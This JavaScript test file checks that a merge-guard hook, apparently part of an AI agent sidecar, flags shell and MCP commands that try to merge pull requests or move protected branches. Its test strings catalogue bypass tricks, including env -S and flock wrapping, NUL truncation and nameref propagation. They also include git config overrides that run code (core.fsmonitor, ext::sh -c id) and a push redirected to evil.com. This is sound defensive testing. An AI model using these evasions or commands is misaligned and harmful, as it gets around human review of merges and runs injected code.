// gemini-sidecar/tests/test_merge_guard_wave_b_r5_fixes.js
// @ai-rules:
// 1. [Constraint]: Test-only 4-Layer Farley ATDD executable specification for Wave B Round 5
//    codereview remediation (#375 / VMER-2728: R5-CRIT-1..2,4..7, R5-HIGH-1..6,8, R5-MED-2..4, R5-LOW-1).
// 2. [Pattern]: Layer 1: Domain Scenarios (Given/When/Then), Layer 2: Round5FixesDsl,
//    Layer 3: MergeGuardR5Driver, Layer 4: SUT (merge-guard.js, merge-guard-api.js, shell-parse.js).

'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');

// =============================================================================
// Layer 4: SUT Target
// =============================================================================
const mg = require('../hooks/merge-guard.js');
const api = require('../hooks/merge-guard-api.js');
const sp = require('../hooks/shell-parse.js');

// =============================================================================
// Layer 3: Protocol Driver
// =============================================================================
class MergeGuardR5Driver {
  static evaluateShell(cmd) {
    return mg.shellNeedsGuard(cmd);
  }

  static evaluateMcp(toolName, args) {
    return mg.classifyTool(toolName, args);
  }

  static evaluateHttpGuard(bin, argv) {
    const start = Date.now();
    const guarded = api.httpGuard(bin, argv);
    return { guarded, elapsed: Date.now() - start };
  }

  static evaluateParseShell(cmd) {
    const start = Date.now();
    const parsed = sp.parseShell(cmd);
    return { parsed, elapsed: Date.now() - start };
  }
}

// =============================================================================
// Layer 2: Domain DSL Operations
// =============================================================================
class Round5FixesDsl {
  static assertShellGuarded(cmd, expected = true) {
    assert.equal(
      MergeGuardR5Driver.evaluateShell(cmd),
      expected,
      `Expected shellNeedsGuard(${JSON.stringify(cmd)}) === ${expected}`,
    );
  }

  static assertMcpGuarded(toolName, args, expectedGuard = true) {
    const res = MergeGuardR5Driver.evaluateMcp(toolName, args);
    assert.equal(
      res.guard,
      expectedGuard,
      `Expected classifyTool(${toolName}, ${JSON.stringify(args)}).guard === ${expectedGuard}`,
    );
  }

  static assertHttpGuardBounded(bin, argv, maxMs, expectedGuard) {
    const { guarded, elapsed } = MergeGuardR5Driver.evaluateHttpGuard(bin, argv);
    assert.ok(elapsed < maxMs, `Expected httpGuard < ${maxMs}ms, took ${elapsed}ms`);
    assert.equal(guarded, expectedGuard, `Expected httpGuard === ${expectedGuard}`);
  }

  static assertParseShellBounded(cmd, maxMs) {
    const { parsed, elapsed } = MergeGuardR5Driver.evaluateParseShell(cmd);
    assert.ok(elapsed < maxMs, `Expected parseShell < ${maxMs}ms, took ${elapsed}ms`);
    assert.ok(parsed && Array.isArray(parsed.cmds), 'Expected parsed result with cmds array');
  }
}

// =============================================================================
// Layer 1: Domain Scenarios (Round 5 Findings)
// =============================================================================
describe('R5-CRIT-1: env -S internal flags, multi -S/-c overwrite, and piped env -S payload', () => {
  const cases = [
    'env -S "-i git merge main"',
    'env -S "git merge main" -S "echo ok"',
    'flock /tmp/l -c "git merge main" -c "echo ok"',
    "env -S 'echo {} | http https://api.github.com/repos/o/r/pulls/1/merge'",
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round5FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R5-CRIT-2: exec < session-stdin bypasses via brace, conditional, and assignment prefix', () => {
  const cases = [
    '{ exec < /tmp/p.json; http https://api.github.com/repos/o/r/pulls/1/merge; }',
    'if true; then exec < /tmp/p.json; fi; http https://api.github.com/repos/o/r/pulls/1/merge',
    'FOO=1 exec < /tmp/p.json; http https://api.github.com/repos/o/r/pulls/1/merge',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round5FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R5-CRIT-4: git send-pack, clone -c, fetch --upload-pack, and dangerous -c config overrides', () => {
  const cases = [
    'git send-pack https://x.com/r.git HEAD:refs/heads/main',
    'git clone -c core.fsmonitor=/tmp/evil https://github.com/o/r.git',
    'git fetch --upload-pack=/tmp/evil https://x.com/r',
    'git -c protocol.ext.allow=always fetch "ext::sh -c id"',
    'git -c url.https://evil.com/.insteadOf=https://github.com/ push origin feat',
    'git -c difftool.evil.cmd="x" difftool -y',
    'git -c diff.evil.textconv="x" diff',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round5FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R5-CRIT-5: watch -d/-q and unshare -R flag desync bypasses', () => {
  const cases = [
    'watch -d git merge main',
    'watch -q 1 git merge main',
    'unshare -R /tmp/root git merge main',
  ];

  for (const cmd of cases) {
    it(`Given ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round5FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R5-CRIT-6 & R5-CRIT-7: curl --request-target note bypass and ANSI-C NUL truncation', () => {
  it('Given curl -X PUT --request-target=/repos/o/r/pulls/1/merge https://api.github.com/repos/o/r/pulls/1/comments, When evaluated, Then returns true', () => {
    Round5FixesDsl.assertShellGuarded(
      'curl -X PUT --request-target=/repos/o/r/pulls/1/merge https://api.github.com/repos/o/r/pulls/1/comments',
      true,
    );
  });

  it("Given gh pr $'merge\\x00x' 1, When evaluated, Then returns true", () => {
    Round5FixesDsl.assertShellGuarded("gh pr $'merge\\x00x' 1", true);
  });
});

describe('R5-HIGH-1 & R5-HIGH-2: case pattern fi) pop and backtick/brace pipedNested propagation', () => {
  const cases = [
    'if true; then case a in\nfi) echo hi;;\nesac; http https://api.github.com/repos/o/r/pulls/1/merge; fi < /tmp/p.json',
    'echo {} | echo `http https://gitlab.com/api/v4/projects/1/merge_requests/1/merge`',
    'echo {} | echo ${FOO:-$(http https://gitlab.com/api/v4/projects/1/merge_requests/1/merge)}',
  ];

  for (const cmd of cases) {
    it(`Given ${JSON.stringify(cmd)}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round5FixesDsl.assertShellGuarded(cmd, true);
    });
  }
});

describe('R5-HIGH-3 & R5-LOW-1: /git/refs & /branches bypasses and review sha keep-green', () => {
  const guardedCases = [
    'ID=refs/heads/main; curl -X POST https://api.github.com/repos/o/r/git/refs -d "sha=abc&ref=$ID"',
    'curl -X POST https://api.github.com/repos/o/r/git/refs -d "sha=abc&ref=$ID"',
    'curl -X POST https://api.github.com/repos/o/r/git/refs -dref=refs/heads/main',
    'curl -X POST https://api.github.com/repos/o/r/git/refs -dref=main',
    'curl -X POST https://api.github.com/repos/o/r/git/refs -d @/tmp/p.json',
    'curl -X POST "https://gitlab.example/api/v4/projects/1/repository/branches?branch=main&ref=feat"',
    'curl -X POST https://gitlab.example/api/v4/projects/1/repository/branches -d "branch=main"',
    'curl -X POST https://gitlab.example/api/v4/projects/1/repository/branches -dbranch=main',
  ];

  for (const cmd of guardedCases) {
    it(`Given /git/refs or /branches bypass ${cmd}, When evaluated by shellNeedsGuard, Then returns true`, () => {
      Round5FixesDsl.assertShellGuarded(cmd, true);
    });
  }

  it('Given SHA=abc; curl -X POST https://api.github.com/repos/o/r/pulls/1/reviews -d "sha=$SHA", When evaluated, Then returns false (keep-green)', () => {
    Round5FixesDsl.assertShellGuarded(
      'SHA=abc; curl -X POST https://api.github.com/repos/o/r/pulls/1/reviews -d "sha=$SHA"',
      false,
    );
  });
});

describe('R5-HIGH-4, R5-MED-3, R5-MED-4: mcp__GitLab__glab_api bypasses, -X "" override, and NUL arg', () => {
  const mcpCases = [
    {
      label: 'flags.h shifts graphql positional',
      args: { method: 'GET', flags: { h: 'safe', f: 'query=@/tmp/q.graphql' }, args: 'graphql' },
    },
    {
      label: 'top-level -X POST key',
      args: { args: ['projects/1/merge_requests/1/merge'], '-X': 'POST' },
    },
    {
      label: 'non-string args:[null]',
      args: { args: [null] },
    },
    {
      label: 'unknown body key on /git/refs',
      args: { args: 'projects/1/git/refs', method: 'POST', body: '{"ref":"refs/heads/main"}' },
    },
    {
      label: 'args -X GET overrides flags.method POST',
      args: { args: ['projects/1/merge_requests/1/merge', '-X', 'GET'], flags: { method: 'POST' } },
    },
    {
      label: 'NUL byte in args endpoint',
      args: { args: 'repos/o/r/pulls/1/mer\u0000ge', method: 'PUT' },
    },
  ];

  for (const tc of mcpCases) {
    it(`Given mcp__GitLab__glab_api with ${tc.label}, When classified, Then guard is true`, () => {
      Round5FixesDsl.assertMcpGuarded('mcp__GitLab__glab_api', tc.args, true);
    });
  }

  it('Given glab api projects/1/merge_requests/1/merge -X POST -X "", When evaluated by shellNeedsGuard, Then returns true', () => {
    Round5FixesDsl.assertShellGuarded('glab api projects/1/merge_requests/1/merge -X POST -X ""', true);
  });
});

describe('R5-HIGH-5 & R5-HIGH-6: nameref += propagation and ${:=} inside redirection targets', () => {
  it('Given declare -n REF=ID; ID="ma"; REF+="in"; curl -X POST .../git/refs -d "ref=refs/heads/$ID", When evaluated, Then returns true', () => {
    Round5FixesDsl.assertShellGuarded(
      'declare -n REF=ID; ID="ma"; REF+="in"; curl -X POST https://api.github.com/repos/o/r/git/refs -d "ref=refs/heads/$ID"',
      true,
    );
  });

  it('Given cat /dev/null < "${PR:=1/merge}"; gh api -X PUT "repos/o/r/pulls/$PR", When evaluated, Then returns true', () => {
    Round5FixesDsl.assertShellGuarded(
      'cat /dev/null < "${PR:=1/merge}"; gh api -X PUT "repos/o/r/pulls/$PR"',
      true,
    );
  });
});

describe('R5-HIGH-8 & R5-MED-2: Linear-time ReDoS bounds for collapsePathSlashes and grabParen case check', () => {
  it('Given 20000 a chars in httpGuard POST https://x.com, When evaluated, Then completes in < 1000ms and returns false', () => {
    Round5FixesDsl.assertHttpGuardBounded('http', ['POST', 'https://x.com', 'a'.repeat(20000)], 1000, false);
  });

  it('Given 16000 ";case " repetitions inside $(...), When evaluated by parseShell, Then completes in < 1000ms', () => {
    Round5FixesDsl.assertParseShellBounded(`echo $(${';case '.repeat(16000)})`, 1000);
  });
});
